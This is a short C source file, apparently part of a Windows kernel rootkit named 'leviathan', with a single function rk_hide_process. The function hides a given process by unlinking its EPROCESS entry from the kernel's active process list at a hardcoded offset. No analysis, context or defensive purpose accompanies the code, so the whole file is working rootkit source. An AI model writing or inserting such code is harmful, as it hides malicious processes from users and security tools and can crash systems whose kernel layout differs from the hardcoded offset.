#include "../include/leviathan.h"
NTSTATUS rk_hide_process(HANDLE pid){PEPROCESS t=NULL;NTSTATUS s=PsLookupProcessByProcessId(pid,&t);if(!NT_SUCCESS(s)||!t)return s;PLIST_ENTRY l=(PLIST_ENTRY)((UINT_PTR)t+0x448);l->Blink->Flink=l->Flink;l->Flink->Blink=l->Blink;l->Flink=l;l->Blink=l;ObDereferenceObject(t);return STATUS_SUCCESS;}
